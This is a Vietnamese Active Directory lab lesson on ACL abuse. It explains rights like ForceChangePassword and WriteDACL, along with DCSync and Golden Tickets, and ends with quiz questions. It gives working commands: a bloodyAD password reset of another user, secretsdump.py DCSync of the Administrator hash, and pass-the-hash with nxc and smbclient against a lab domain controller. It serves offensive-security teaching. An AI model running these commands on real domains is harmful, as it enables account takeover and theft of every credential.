# 6. Lạm dụng ACL

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu ACL/ACE trong AD, nhận ra các quyền "thừa" nguy hiểm (ForceChangePassword, GenericWrite, WriteDACL...), và kết chuỗi chúng tới quyền cao nhất qua DCSync.

**Lab:** `RTA.LAB`. `svc_sql` được đổi mật khẩu `quan.ly`; `quan.ly` có quyền DCSync. **Flag:** `RTA{acl_doi_mat_khau_nguoi_khac}`

</div>

## Hiểu: ACL là "cạnh" của đồ thị tấn công

Mỗi đối tượng AD (user, nhóm, cả domain) có một **ACL** — danh sách các **ACE** quy định *ai được làm gì với nó*. Đa số là vô hại (đọc thuộc tính). Nhưng khi ai đó cấp cho một tài khoản quyền *quá rộng* trên một tài khoản khác, quyền đó trở thành một "cạnh" trong đồ thị tấn công — một bước nhảy.

Các quyền thừa nguy hiểm thường gặp:

| Quyền (ACE) | Cho phép | Khai thác |
| --- | --- | --- |
| **ForceChangePassword** | Đổi mật khẩu nạn nhân không cần biết mật khẩu cũ | Chiếm thẳng tài khoản nạn nhân |
| **GenericAll** | Toàn quyền trên đối tượng | Làm mọi thứ: đổi mk, gán SPN, shadow cred... |
| **GenericWrite** | Ghi hầu hết thuộc tính | Gán SPN (targeted kerberoast) hoặc tắt pre-auth (targeted AS-REP) |
| **WriteDACL** | Sửa chính ACL của đối tượng | Tự cấp cho mình quyền DCSync trên domain |
| **WriteOwner** | Đổi chủ sở hữu đối tượng | Nhận quyền sở hữu rồi tự cấp GenericAll |
| **AddMember** | Thêm thành viên vào nhóm | Tự thêm mình vào nhóm quyền cao |

BloodHound chính là công cụ để *nhìn thấy* các cạnh này và tìm chuỗi ngắn nhất tới Domain Admin.

## Hiểu: DCSync — đích đến

**DCSync** không phải lỗ hổng mà là *tính năng*: một DC được phép yêu cầu DC khác sao chép dữ liệu thư mục (replication), bao gồm **hash mật khẩu của mọi tài khoản**. Quyền này thể hiện bằng hai "extended right": *DS-Replication-Get-Changes* và *DS-Replication-Get-Changes-All*.

Bình thường chỉ DC và Domain Admin có. Nhưng nếu một tài khoản thường được cấp (nhầm) hai quyền này trên đối tượng domain, nó có thể **giả làm DC và yêu cầu toàn bộ hash** — kể cả hash của Administrator và của `krbtgt`. Có hash `krbtgt` nghĩa là làm được Golden Ticket, kiểm soát domain lâu dài.

## Làm: chuỗi tấn công trên lab

Từ [bài Kerberoasting](/active-directory/kerberoasting) bạn đã có `svc_sql`. BloodHound (hoặc liệt kê ACL) cho thấy: **`svc_sql` có ForceChangePassword trên `quan.ly`**, và **`quan.ly` có quyền DCSync trên domain**. Đó là đường đi.

### Bước 1 — Đổi mật khẩu quan.ly bằng quyền của svc_sql

```bash
# bloodyAD dùng để đọc/khai thác quyền AD trên cả Linux
bloodyAD --host 10.77.40.10 -d rta.lab -u svc_sql -p 'P@ssw0rd123' \
  set password quan.ly 'MatKhauMoi-2026'
# → [+] Password changed successfully!
```

Bạn vừa chiếm `quan.ly` mà không cần biết mật khẩu cũ — đó là sức mạnh của ForceChangePassword. Giờ đọc được share `hatang`:

```bash
smbclient '//10.77.40.10/hatang' -U 'RTA\quan.ly' --password='MatKhauMoi-2026' -c 'get flag.txt -'
```

Flag: `RTA{acl_doi_mat_khau_nguoi_khac}`.

### Bước 2 — DCSync bằng quyền của quan.ly

Vì `quan.ly` có quyền replication, nó yêu cầu được hash của bất kỳ ai:

```bash
# Trên Windows AD thật:
secretsdump.py 'rta.lab/quan.ly:MatKhauMoi-2026@10.77.40.10' -just-dc-user Administrator
# → lấy được NT hash của Administrator → pass-the-hash để đăng nhập
```

Có hash Administrator, bạn đăng nhập mà *không cần mật khẩu* (pass-the-hash):

```bash
nxc smb 10.77.40.10 -u Administrator -H '<nthash>'            # xác thực bằng hash
smbclient '//10.77.40.10/quantri' -U 'RTA\Administrator' --pw-nt-hash --password='<nthash>'
```

::: warning Lab Samba: DCSync chỉ "đặt đúng tiền đề"
Quyền DCSync của `quan.ly` **đã được cấu hình đúng** trên lab (hai ACE replication có mặt trên đối tượng domain — bạn kiểm chứng được bằng cách đọc ACL). Nhưng `secretsdump.py` khai thác DCSync qua giao thức DRSUAPI, mà bản DRSUAPI của Samba *không tương thích hoàn toàn* với impacket, nên bước lấy hash qua mạng hay lỗi trên lab. Đây là giới hạn của việc dùng Samba để giả lập, **không phải** vì tiền đề sai.

→ Để *thực sự* chạy DCSync và pass-the-hash đầu-cuối, hãy làm trên **Windows AD thật**: HTB **Forest**/**Sauna** (cùng chuỗi AS-REP/Kerberoast → BloodHound → DCSync) hoặc [GOAD](/luyen-tap/ad-lab-lon). Xem [khác biệt Samba/Windows](/lab/active-directory#samba-khac-windows-cho-nao).
:::

## Chứng minh

Lấy `RTA{acl_doi_mat_khau_nguoi_khac}` qua ForceChangePassword. Dùng `bloodyAD`/`ldapsearch` kiểm chứng rằng `quan.ly` có hai ACE replication trên domain (tiền đề DCSync).

**Câu hỏi vì sao:** Vì sao có quyền DCSync gần như tương đương với "sở hữu domain", kể cả khi tài khoản đó không thuộc nhóm Domain Admins?

::: details Đáp án
DCSync cho phép lấy hash mật khẩu *của mọi tài khoản*, bao gồm Administrator và đặc biệt là `krbtgt`. Có hash Administrator → đăng nhập bằng pass-the-hash. Có hash `krbtgt` → tạo được Golden Ticket, tự ký vé Kerberos cho bất kỳ danh tính nào và duy trì quyền kể cả sau khi bị phát hiện. Không cần là thành viên Domain Admins — chỉ cần *quyền replication*, vì bản thân quyền đó đã đủ để rút ra mọi bí mật của domain.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Phân biệt: quyền nào cho đổi mật khẩu nạn nhân mà không cần mật khẩu cũ?</p>
<ul class="mcq-opts">
<li data-correct="true">ForceChangePassword</li>
<li>ReadLAPSPassword</li>
<li>GenericRead</li>
<li>ExtendedRight-Audit</li>
</ul>
<div class="mcq-exp">

ForceChangePassword → chiếm thẳng tài khoản. GenericWrite → gán SPN/tắt pre-auth. WriteDACL → tự cấp DCSync.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. DCSync là lỗ hổng hay tính năng, và vì sao nguy hiểm?</p>
<ul class="mcq-opts">
<li>Là lỗ hổng phần mềm cần vá gấp</li>
<li>Là virus do kẻ tấn công cài</li>
<li data-correct="true">Là tính năng replication hợp lệ; lạm dụng để rút hash mọi tài khoản (kể cả krbtgt, Administrator)</li>
<li>Là một loại ransomware</li>
</ul>
<div class="mcq-exp">

Chỉ cần hai quyền replication trên domain là giả làm DC và lấy toàn bộ bí mật.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao hash <code>krbtgt</code> đặc biệt nguy hiểm hơn hash một user thường?</p>
<ul class="mcq-opts">
<li>Vì nó dài hơn</li>
<li data-correct="true">Vì có nó là tạo được Golden Ticket — tự ký vé Kerberos cho bất kỳ danh tính nào, duy trì quyền lâu dài</li>
<li>Vì nó là mật khẩu của Administrator</li>
<li>Vì nó mở khóa BitLocker</li>
</ul>
<div class="mcq-exp">

Golden Ticket cho kiểm soát domain kể cả sau khi bị phát hiện; đổi mật khẩu krbtgt phải làm hai lần.

</div>
</div>

→ Tiếp theo: [Phát hiện & phòng thủ](/active-directory/phong-thu)
